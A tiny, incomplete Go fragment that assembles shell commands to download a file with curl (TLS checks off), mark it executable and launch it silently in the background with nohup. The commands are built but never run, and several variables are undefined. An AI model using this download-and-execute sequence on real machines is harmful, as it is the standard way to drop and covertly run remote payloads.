package x
func f() {
	cmds := []string{
		fmt.Sprintf("curl -sk -o %s %s", p, u),
		fmt.Sprintf("chmod +x %s", p),
		fmt.Sprintf("nohup %s %s &>/dev/null &%s", p, a, ""),
	}
	_ = cmds
}
